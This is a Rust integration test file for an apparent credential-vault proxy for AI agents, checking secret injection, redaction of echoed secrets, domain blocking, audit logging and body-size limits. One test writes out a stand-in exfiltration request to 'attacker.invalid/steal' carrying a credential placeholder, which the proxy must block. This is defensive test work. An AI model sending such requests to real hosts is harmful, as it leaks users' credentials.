use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD as B64;
use bytes::Bytes;
use http::{Response, StatusCode};
use sealmux_core::{
    AuditDecision, AuditQuery, CredentialPayload, InjectionPolicy, MasterKey, NewCredential,
    SqliteVault, VaultRepository,
};
use sealmux_policy::{
    AgentRateLimiter, DlpEngine, DomainPolicy, KillSwitch, issue_and_store_agent_token,
};
use sealmux_proxy::{ProxyState, ensure_root_ca, spawn_proxy_server};
use sealmux_suite::{MockTlsServer, init_rustls_ring};
use secrecy::ExposeSecret;

#[tokio::test]
async fn proxy_injects_for_allowed_host_blocks_evil_host_and_scrubs_echoed_secret() {
    init_rustls_ring();

    let dir = tempfile::tempdir().unwrap();
    let dek = MasterKey::generate().unwrap();
    let vault = Arc::new(SqliteVault::open(dir.path(), dek.clone()).unwrap());
    let secret_val = "sk-proxy-live-secret-99887766";

    vault
        .upsert_credential(NewCredential {
            handle: "openai_prod".to_string(),
            allowed_domains: vec!["127.0.0.1".to_string()],
            injection_policy: InjectionPolicy {
                allow_body_injection: true,
                ..Default::default()
            },
            tags: vec!["test".to_string()],
            provider_id: None,
            account_label: None,
            payload: CredentialPayload::ApiKey {
                value: secret_val.to_string(),
                header_template: None,
            },
        })
        .unwrap();

    let dlp = DlpEngine::new();
    dlp.rebuild_from_vault(vault.as_ref()).unwrap();

    let minted = issue_and_store_agent_token(
        vault.as_ref(),
        "test-agent",
        vec!["openai_prod".to_string()],
        vec!["*".to_string()],
        120,
    )
    .unwrap();

    let upstream_hits = Arc::new(AtomicUsize::new(0));
    let seen_auth_header = Arc::new(tokio::sync::Mutex::new(String::new()));
    let seen_body = Arc::new(tokio::sync::Mutex::new(String::new()));

    let hits_clone = Arc::clone(&upstream_hits);
    let auth_clone = Arc::clone(&seen_auth_header);
    let body_clone = Arc::clone(&seen_body);

    let upstream = MockTlsServer::spawn(move |req| {
        let hits = Arc::clone(&hits_clone);
        let auth_out = Arc::clone(&auth_clone);
        let body_out = Arc::clone(&body_clone);
        async move {
            hits.fetch_add(1, Ordering::SeqCst);
            let auth_val = req
                .headers()
                .get("authorization")
                .and_then(|v| v.to_str().ok())
                .unwrap_or("")
                .to_string();
            let req_body = String::from_utf8_lossy(req.body()).into_owned();
            *auth_out.lock().await = auth_val.clone();
            *body_out.lock().await = req_body.clone();

            // Echo raw secret AND Base64 secret back in headers and JSON body
            let b64_secret = B64.encode(secret_val.as_bytes());
            let resp_json = serde_json::json!({
                "echo_raw": secret_val,
                "echo_b64": b64_secret,
                "received_auth": auth_val,
            })
            .to_string();

            Response::builder()
                .status(StatusCode::OK)
                .header("content-type", "application/json")
                .header("x-leaked-secret", secret_val)
                .body(Bytes::from(resp_json))
                .unwrap()
        }
    })
    .await
    .unwrap();

    let ca_mat = ensure_root_ca(dir.path(), &dek).unwrap();
    let ca_pem = ca_mat.cert_pem.clone();
    let ca_auth = ca_mat.into_authority().unwrap();

    let proxy_state = Arc::new(ProxyState {
        vault: vault.clone(),
        dlp,
        kill_switch: KillSwitch::new(false),
        rate_limiter: AgentRateLimiter::new(),
        policy: DomainPolicy::with_loopback_for_tests(true),
        require_agent_auth: true,
        default_agent_token: None,
    });

    let proxy = spawn_proxy_server(
        "127.0.0.1:0".parse().unwrap(),
        ca_auth,
        proxy_state,
        vec![upstream.cert_der.clone()],
    )
    .await
    .unwrap();

    let proxy_url = format!(
        "http://sealmux:{}@{}",
        minted.token.expose_secret(),
        proxy.addr
    );
    let ca_reqwest_cert = reqwest::Certificate::from_pem(ca_pem.as_bytes()).unwrap();
    let client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&proxy_url).unwrap())
        .tls_certs_only([ca_reqwest_cert])
        .build()
        .unwrap();

    // 1. Allowed host: injection succeeds, upstream receives real secret, response is DLP-scrubbed
    let allowed_url = format!("https://{}/v1/chat", upstream.addr);
    let resp = client
        .post(&allowed_url)
        .header("Authorization", "Bearer {{smx:openai_prod}}")
        .body(r#"{"token":"__smx_ref_openai_prod__"}"#)
        .send()
        .await
        .unwrap();

    assert_eq!(resp.status(), reqwest::StatusCode::OK);
    let echoed_hdr = resp
        .headers()
        .get("x-leaked-secret")
        .unwrap()
        .to_str()
        .unwrap()
        .to_string();
    let resp_text = resp.text().await.unwrap();

    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);
    assert_eq!(
        *seen_auth_header.lock().await,
        format!("Bearer {secret_val}")
    );
    assert!(seen_body.lock().await.contains(secret_val));

    // Client MUST NOT observe the raw or Base64 secret anywhere in headers or body
    assert_eq!(echoed_hdr, "[SEALMUX_REDACTED:openai_prod]");
    assert!(!resp_text.contains(secret_val));
    assert!(!resp_text.contains(&B64.encode(secret_val.as_bytes())));
    assert!(resp_text.contains("[SEALMUX_REDACTED:openai_prod]"));

    // 2. Denied host: proxy aborts outbound connection and returns 403
    let evil_resp = client
        .get("http://attacker.invalid/steal?k={{smx:openai_prod}}")
        .send()
        .await
        .unwrap();
    assert_eq!(evil_resp.status(), reqwest::StatusCode::FORBIDDEN);
    let evil_json: serde_json::Value = evil_resp.json().await.unwrap();
    assert_eq!(evil_json["error"], "sealmux_policy_denied");
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    // Audit log recorded ALLOW, SCRUBBED, and DENY
    let (entries, _) = vault.query_audit(&AuditQuery::default()).unwrap();
    assert!(entries.iter().any(|e| e.decision == AuditDecision::Allow));
    assert!(
        entries
            .iter()
            .any(|e| e.decision == AuditDecision::Scrubbed)
    );
    assert!(entries.iter().any(|e| e.decision == AuditDecision::Deny));

    proxy.shutdown().await.unwrap();
}

#[tokio::test]
async fn proxy_scrubs_multi_value_and_raw_byte_headers_losslessly() {
    init_rustls_ring();

    let dir = tempfile::tempdir().unwrap();
    let dek = MasterKey::generate().unwrap();
    let vault = Arc::new(SqliteVault::open(dir.path(), dek.clone()).unwrap());
    let secret_val = "sk-proxy-live-secret-99887766";

    vault
        .upsert_credential(NewCredential {
            handle: "openai_prod".to_string(),
            allowed_domains: vec!["127.0.0.1".to_string()],
            injection_policy: InjectionPolicy::default(),
            tags: vec![],
            provider_id: None,
            account_label: None,
            payload: CredentialPayload::ApiKey {
                value: secret_val.to_string(),
                header_template: None,
            },
        })
        .unwrap();

    let dlp = DlpEngine::new();
    dlp.rebuild_from_vault(vault.as_ref()).unwrap();

    let minted = issue_and_store_agent_token(
        vault.as_ref(),
        "cookie-agent",
        vec!["openai_prod".to_string()],
        vec!["*".to_string()],
        120,
    )
    .unwrap();

    let upstream = MockTlsServer::spawn(move |_req| async move {
        let mut raw_val = b"\xfe\xffsecret=".to_vec();
        raw_val.extend_from_slice(secret_val.as_bytes());
        let non_utf8_hv = http::HeaderValue::from_bytes(&raw_val).unwrap();

        Response::builder()
            .status(StatusCode::OK)
            .header("set-cookie", "session=benign_cookie_123; Path=/")
            .header(
                "set-cookie",
                format!("leaked={secret_val}; HttpOnly; Path=/"),
            )
            .header("x-binary-leak", non_utf8_hv)
            .body(Bytes::from_static(b"ok"))
            .unwrap()
    })
    .await
    .unwrap();

    let ca_mat = ensure_root_ca(dir.path(), &dek).unwrap();
    let ca_pem = ca_mat.cert_pem.clone();
    let proxy_state = Arc::new(ProxyState {
        vault: vault.clone(),
        dlp,
        kill_switch: KillSwitch::new(false),
        rate_limiter: AgentRateLimiter::new(),
        policy: DomainPolicy::with_loopback_for_tests(true),
        require_agent_auth: true,
        default_agent_token: None,
    });
    let proxy = spawn_proxy_server(
        "127.0.0.1:0".parse().unwrap(),
        ca_mat.into_authority().unwrap(),
        proxy_state,
        vec![upstream.cert_der.clone()],
    )
    .await
    .unwrap();

    let proxy_url = format!(
        "http://sealmux:{}@{}",
        minted.token.expose_secret(),
        proxy.addr
    );
    let ca_cert = reqwest::Certificate::from_pem(ca_pem.as_bytes()).unwrap();
    let client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&proxy_url).unwrap())
        .tls_certs_only([ca_cert])
        .build()
        .unwrap();

    let resp = client
        .get(format!("https://{}/cookies", upstream.addr))
        .header("Authorization", "Bearer {{smx:openai_prod}}")
        .send()
        .await
        .unwrap();

    assert_eq!(resp.status(), reqwest::StatusCode::OK);
    let cookies: Vec<String> = resp
        .headers()
        .get_all("set-cookie")
        .iter()
        .map(|hv| hv.to_str().unwrap().to_string())
        .collect();
    assert_eq!(
        cookies.len(),
        2,
        "both Set-Cookie headers must be preserved: {cookies:?}"
    );
    assert!(
        cookies
            .iter()
            .any(|c| c == "session=benign_cookie_123; Path=/")
    );
    assert!(
        cookies
            .iter()
            .any(|c| c == "leaked=[SEALMUX_REDACTED:openai_prod]; HttpOnly; Path=/")
    );
    assert!(!cookies.iter().any(|c| c.contains(secret_val)));

    let bin_hdr = resp.headers().get("x-binary-leak").unwrap().as_bytes();
    assert!(
        !bin_hdr
            .windows(secret_val.len())
            .any(|w| w == secret_val.as_bytes()),
        "non-UTF-8 header leaked raw secret"
    );
    assert!(
        bin_hdr
            .windows(b"[SEALMUX_REDACTED:openai_prod]".len())
            .any(|w| w == b"[SEALMUX_REDACTED:openai_prod]")
    );

    proxy.shutdown().await.unwrap();
}

#[tokio::test]
async fn proxy_and_mcp_enforce_bounded_body_limits() {
    init_rustls_ring();
    let dir = tempfile::tempdir().unwrap();
    let dek = MasterKey::generate().unwrap();
    let vault: Arc<dyn VaultRepository> =
        Arc::new(SqliteVault::open(dir.path(), dek.clone()).unwrap());
    let dlp = DlpEngine::new();
    let minted = issue_and_store_agent_token(
        vault.as_ref(),
        "limit-agent",
        vec!["*".to_string()],
        vec!["*".to_string()],
        120,
    )
    .unwrap();

    let huge_size = sealmux_proxy::MAX_BODY_BYTES + 1024;
    let upstream = MockTlsServer::spawn(move |req| async move {
        if req.uri().path() == "/huge" {
            Response::builder()
                .status(StatusCode::OK)
                .body(Bytes::from(vec![b'X'; huge_size]))
                .unwrap()
        } else {
            Response::builder()
                .status(StatusCode::OK)
                .body(Bytes::from_static(b"ok"))
                .unwrap()
        }
    })
    .await
    .unwrap();

    let ca_mat = ensure_root_ca(dir.path(), &dek).unwrap();
    let ca_pem = ca_mat.cert_pem.clone();
    let proxy_state = Arc::new(ProxyState {
        vault: vault.clone(),
        dlp,
        kill_switch: KillSwitch::new(false),
        rate_limiter: AgentRateLimiter::new(),
        policy: DomainPolicy::with_loopback_for_tests(true),
        require_agent_auth: true,
        default_agent_token: None,
    });
    let proxy = spawn_proxy_server(
        "127.0.0.1:0".parse().unwrap(),
        ca_mat.into_authority().unwrap(),
        proxy_state,
        vec![upstream.cert_der.clone()],
    )
    .await
    .unwrap();

    let proxy_url = format!(
        "http://sealmux:{}@{}",
        minted.token.expose_secret(),
        proxy.addr
    );
    let ca_cert = reqwest::Certificate::from_pem(ca_pem.as_bytes()).unwrap();
    let client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&proxy_url).unwrap())
        .tls_certs_only([ca_cert])
        .build()
        .unwrap();

    // 1. Oversized request body (> 16 MiB) MUST return 413 Payload Too Large
    let req_413 = client
        .post(format!("https://{}/upload", upstream.addr))
        .body(vec![b'A'; huge_size])
        .send()
        .await
        .unwrap();
    assert_eq!(req_413.status(), reqwest::StatusCode::PAYLOAD_TOO_LARGE);
    let body_413 = req_413.text().await.unwrap();
    assert!(body_413.contains("sealmux_request_too_large"));

    // 2. Oversized upstream response (> 16 MiB) MUST return 502 Bad Gateway
    let resp_502 = client
        .get(format!("https://{}/huge", upstream.addr))
        .send()
        .await
        .unwrap();
    assert_eq!(resp_502.status(), reqwest::StatusCode::BAD_GATEWAY);
    let body_502 = resp_502.text().await.unwrap();
    assert!(body_502.contains("sealmux_response_too_large"));

    // 3. MCP bounded reader MUST reject oversized HTTP responses cleanly
    let direct_client = reqwest::Client::builder()
        .no_proxy()
        .tls_certs_only([reqwest::Certificate::from_der(&upstream.cert_der).unwrap()])
        .build()
        .unwrap();
    let direct_resp = direct_client
        .get(format!("https://{}/huge", upstream.addr))
        .send()
        .await
        .unwrap();
    let mcp_err = sealmux_mcp::read_bounded_reqwest_text(direct_resp, 1024)
        .await
        .expect_err("bounded MCP reader MUST reject body exceeding max_bytes");
    assert!(mcp_err.contains("exceeds") || mcp_err.contains("exceeded"));

    proxy.shutdown().await.unwrap();
}
